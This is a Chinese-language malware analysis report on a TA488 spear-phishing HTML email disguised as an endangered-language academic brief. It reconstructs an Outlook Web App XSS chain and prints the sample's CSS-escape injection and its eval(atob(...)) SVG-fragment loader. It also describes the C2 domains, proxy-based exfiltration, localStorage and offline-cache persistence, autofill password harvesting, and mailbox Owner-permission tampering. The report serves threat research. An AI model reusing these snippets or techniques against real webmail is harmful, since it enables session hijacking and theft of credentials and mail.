# [sample] APT_TA488_LanguageBrief_6897b649：2026 年 7 月 TA488 濒危语言保护学术简报 HTML 鱼叉与 OWA XSS 持久化窃密实样

* **攻击类型**：国家级 APT 鱼叉邮件 HTML 投递与 Webmail XSS 持久化窃密（学术简报正文伪装 + 内联 CSS 隐身覆盖层 + SVG `data:image/svg+xml` URI 碎片拼装 JS 载荷 + Outlook Web App（OWA）会话劫持与邮箱权限篡改）
* **活跃时间与地区**：2026 年 7 月 29 日捕获 · 面向语言学学者、数字档案研究者及少数群体广播记者等学术与非政府组织目标 · 实测 HTML 样本 `ta488.html` 全长 `68,829` 字节（内嵌混淆/分片 JS 解码后达 `44,867` 字节），原文与样本未披露具体受害人数量或感染规模。
* **涉事软件与样本**：
  * **威胁家族与样本文件**：`TA488` · 原始文件名 `ta488.html`（页面标题 `Language Preservation Brief`，体积 `68,829` 字节，尾部附带 `This email was scanned by Bitdefender` 邮件网关扫描尾注）
  * **核心载荷 SHA-256**：`6897b649f29e54d8910459963bbf94ed5c7a4fe66a56bc5962540b226b8e48c4`
  * **C2 域名与代理转发通道**：HTTP C2 域 `acocdn.com`、DNS 隧道域 `asecdns.com`；隐蔽回传借道 `i0.wp.com`–`i3.wp.com`、`images.weserv.nl`、`slack-imgs.com` 图像代理链路及 `api.github.com` 提交记录命令轮询
  * **目标应用与窃密能力**：针对微软 Exchange / Outlook Web App（`/owa/service.svc`、`/owa/sessiondata.ashx`、`owa_offline_db` IndexedDB、`localStorage` 键值 `PageDataPayload.OwaUserDefaultSettings`、`X-OWA-CANARY`、`ReadWriteMailbox` EWS 令牌、邮箱文件夹 `Owner` 共享与自动完成密码窃取）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/TA488_6897b649f29e_6897b649f29e54d8910459963bbf94ed5c7a4fe66a56bc5962540b226b8e48c4.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/TA488_6897b649f29e54d8.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：面向语言学与少数群体研究者的学术简报鱼叉邮件投递

* **行为序列与强迫交互**：
  1. 攻击者面向语言学田野调查学者、数字档案研究人员及少数群体广播记者投递伪装为学术通讯简报的 HTML 邮件 `ta488.html`（文件尾部可见经过 Bitdefender 邮件网关扫描附加的 `This email was scanned by Bitdefender` 页脚，表明其按邮件正文形态经由邮件网关投递至目标收件箱）。
  2. 邮件主体采用双栏排版表格呈现看似常规的学术简报《Language Preservation and Digital Archives》，涵盖太平洋西北方言录音、萨赫勒地区数字词典、西伯利亚北部口述史数字化及少数民族语言广播流媒体等高度贴合目标专业兴趣的四个栏目，诱导目标在 Outlook Web App（OWA）网页版邮箱中打开并浏览邮件。
* **真实诱骗原话 / 界面文案**：

> **【HTML 鱼叉邮件页面标题与正文诱导文案（实样直出）】**
> * `"Language Preservation Brief"`（页面标题：语言保护简报）
> * `"Language Preservation and Digital Archives"`（主标题：语言保护与数字档案）
> * `"Current reporting on endangered-language documentation projects, community-led lexicon work, oral-history digitisation, and minority-language broadcasting notes."`（导语：关于濒危语言记录项目、社区主导词典编纂、口述史数字化及少数民族语言广播动态的近期报道。）
> * 四个分栏标题与摘要关键词：`"Documentation"`（太平洋西北三个未记录方言的高分辨率录音与机器学习标注）、`"Lexicons"`（萨赫勒地区语言数字词典扩充逾 2,000 词条）、`"Oral History"`（西伯利亚北部逾 500 小时老年访谈口述史数字化）、`"Broadcasting"`（面向海外社群的少数民族语言在线广播扩流）
> * `"Prepared by the editorial team for the current reporting period."`（页脚署名：由编辑团队为本报告期编制。）

#### 阶段 2：HTML 邮件正文中触发内联 SVG `onload` 脚本拼装与 DOM 界面遮蔽

* **行为序列与强迫交互**：
  1. 受害者在网页邮箱（OWA）渲染该 HTML 邮件时，页脚社交媒体图标区域（`<div class="social-icons">`）中的首个 `<img>` 元素触发内联 `onload` 事件处理器。
  2. 该事件调用 `eval(atob(...))`，从页面所有 `[contenteditable] span.social-icon img[src*='#']` 元素 `src` 属性的 `#` 片段（fragment）中按序提取 Base64 分片（共 4 个 SVG `data:image/svg+xml;base64,...` 图标，其中第 2 至第 4 个图标 `#` 后拼接出完整的 `44,867` 字节 JavaScript 载荷）并解码执行。
  3. 同时，恶意脚本利用 `<div title="vexih">` 内嵌的畸形 CSS（含 `font-family: "Tahoma}''}"` 闭合逃逸手法）配合前端 JS，将 OWA 页面的菜单弹窗（`div.popupPanel`、`div.modalPanelBackground`、`.contextMenuPopup`）置为隐藏或透明，并移除页面 `<button>` 的 `disabled` 属性，清除自身加载容器 `div[title="vexih"]` 与图片 `src` 中的 `#` 恶意后缀，配合 `owaRequest("UpdateItem", ...)` 将服务器原邮件正文中的 `<div title="vexih">...</div>` 及 `#` 片段载荷抹除，使受害者事后检查邮件源码时无法发现脚本痕迹。
* **真实诱骗原话 / 界面文案**：原文与样本未披露本阶段向受害者展示的额外交互弹窗（界面仅维持正常的学术简报外观，异常 CSS 与 DOM 清理均在后台静默完成）。

#### 阶段 3：ECDH-P256 加密信标初始化与 OWA 浏览器本地缓存持久化投毒

* **行为序列与强迫交互**：
  1. 载荷通过 Web Crypto API（`crypto.subtle`）导入硬编码 P-256 公钥并生成临时 ECDH 密钥对，派生出 256 位 AES-CTR 会话密钥，通过 `checkip.amazonaws.com` 或 `1.1.1.1/cdn-cgi/trace` 获取受害者公网出口 IP，连同 `navigator.userAgent` 经由随机打乱的第三方图像代理（`i0.wp.com`–`i3.wp.com`、`images.weserv.nl`、`slack-imgs.com`）转发给 `acocdn.com`，若 HTTP 通道受阻则通过 Base32 编码子域向 `asecdns.com` 发起 DNS 图片请求外传信标。
  2. 为实现跨刷新驻留，载荷读取或覆写 OWA 保存在浏览器 `localStorage` 中的配置键 `PageDataPayload.OwaUserDefaultSettings`，将加密后的运行时状态（`OwaBackendSyncState`）、解密加载器（`OwaFrontendSyncState`）与 XOR 密钥（`OwaCanary`）伪装为语言/时区偏好设置写入本地存储，每 30 秒通过 `setInterval` 复核并唤醒执行。
  3. 当本地 IndexedDB（`owa_offline_db`）尚未启用离线缓存时，载荷在屏幕外创建 `1px × 1px` 隐藏 `<iframe>` 加载 `/owa/#path=/options/offlinesettings/mode/popup`，自动模拟点击复选框与确认按钮并调用 `SetLayoutSettings` 开启离线缓存，随后向离线邮件缓存（`messages` 对象存储）注入包含 `javascript:` 伪协议 `<iframe>` 的恶意负载以维持持久化触发。
* **真实诱骗原话 / 界面文案**：本阶段所有持久化配置读写与隐藏 `<iframe>` 点击均在不可见位置（`left:-9999px;top:-9999px`）静默执行，未向受害者呈现任何提示文案。

#### 阶段 4：OWA 会话窃取、密码诱捕、邮箱全权共享与多通道远控指令执行

* **行为序列与强迫交互**：
  1. **窃取会话与 EWS 令牌（`!gather_info` / `!ews_token`）**：读取 `X-OWA-CANARY` Cookie 并 POST `/owa/sessiondata.ashx?appcacheclient=0` 盗取 `owaUserConfig` 中的邮箱地址（`UserEmailAddress`）、UPN（`UserPrincipalName`）及完整会话数据（`msanalytics.json`）；随后查询已安装的 `ReadWriteMailbox` 权限扩展并调用 `GetClientAccessToken` 窃取可用于后台访问邮件的 EWS 回调令牌。
  2. **隐形表单诱捕浏览器自动填充凭据（`!gather_autocomplete_password`）**：在页面可视区外（`left:-9999px`）注入带有 `autocomplete="username"` 与 `autocomplete="current-password"` 属性的隐藏输入框，等待 10 秒诱使浏览器自动填充保存的账号与密码并回传 C2。
  3. **强行开启全邮箱文件夹默认共享（`!share_folders`）**：枚举用户根邮箱目录及 `IPF.Note` 邮件文件夹，通过 OWA `UpdateFolder` 接口将 `DistinguishedUser: "Default"` 的权限篡改为 `PermissionLevel: "Owner"`。
  4. **多通道下发与执行远控指令（`!email_commands` / `!github_commands`）**：持续扫描离线邮件缓存（最近 30 封邮件正文）及 GitHub 提交记录检索接口（`https://api.github.com/search/commits?q=...`），匹配带目标 ID 的 AES-CTR 密文指令块（`code` 动态更新能力、`domn` 切换 C2 域、`cmnd` 执行任意 JS 并将结果或文件以 `cmnd_<hash>_<filename>` 回传）。
* **真实诱骗原话 / 界面文案**：本阶段均在已攻陷的 OWA 浏览器会话上下文中静默执行，无可见欺骗提示。

---

### 真实样本静态逆向与代码对抗特征

* **CSS 属性注入闭合与界面元素遮蔽（`ta488.html` 第 63 行）**：
  ```html
  <div title="vexih">
    <style>a {font-family: "Tahoma}''} div[title='vexih'] {position:fixed;opacity:0;width:100%;height:100%;top:0;left:0;z-index:999;cursor:default !important}"}</style>
    <style>a {font-family: "Tahoma}''} div.popupPanel {display:none !important}"}</style>
    <style>a {font-family: "Tahoma}''} div.modalPanelBackground {display:none !important}"}</style>
  </div>
  ```
* **SVG `data:image/svg+xml` 碎片拼装加载与 `onload` 触发（`ta488.html` 第 64 行解码）**：
  ```javascript
  // 第一个 social-icon <img> 的 onload 内联解码逻辑：
  eval(atob(
    [...document.querySelectorAll(`[contenteditable] span.social-icon img[src*='#']`)]
      .map(i => i.src.split('#')[1])
      .join('')
  ))
  ```
* **C2 信道、OWA 持久化键名与远控能力清单（由第 65–67 行 SVG `#` 分片 Base64 解码实证）**：
  * **C2 初始化调用**：`init("BPSpFSmHgk3zW88UbgdGJ2DhUMnKrgyDSqbqXvHKKPNFVu3Tdk8Yjit6fAWjBcGk37vctAAt+PYhLZLv3TmiaIk=", "acocdn.com", "asecdns.com")`
  * **HTTP 图像代理列表**：`i0.wp.com`、`i1.wp.com`、`i2.wp.com`、`i3.wp.com`、`images.weserv.nl`、`slack-imgs.com`
  * **注册任务能力表（`abilities`）**：`!email_commands`、`!ews_token`、`!gather_autocomplete_password`、`!gather_info`、`!github_commands`、`!keepalive`、`!poison_db_cache`、`!share_folders`
  * **服务端邮件自清理接口**：匹配 `_payloadNeedle = "vexih"` 后调用 `/owa/service.svc?action=UpdateItem&PWA=1` 抹除 `<div title="vexih">...</div>` 及 `src="...#..."` 中的 `#` 后缀。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无外部新增网页报告链接（本篇为本地落盘实样单包逆向剖析；同家族战役背景参见仓库同目录 `[APT] TA488语言保护简报水坑与鱼叉HTML定向渗透行动`）。
* **真实下载样本**：
  * `TA488` `ta488.html`：MalwareBazaar 归档 [bazaar.abuse.ch/sample/6897b649f29e54d8910459963bbf94ed5c7a4fe66a56bc5962540b226b8e48c4](https://bazaar.abuse.ch/sample/6897b649f29e54d8910459963bbf94ed5c7a4fe66a56bc5962540b226b8e48c4/) | SHA-256 `6897b649f29e54d8910459963bbf94ed5c7a4fe66a56bc5962540b226b8e48c4` | 本地路径：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/TA488_6897b649f29e_6897b649f29e54d8910459963bbf94ed5c7a4fe66a56bc5962540b226b8e48c4.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/TA488_6897b649f29e54d8.html`
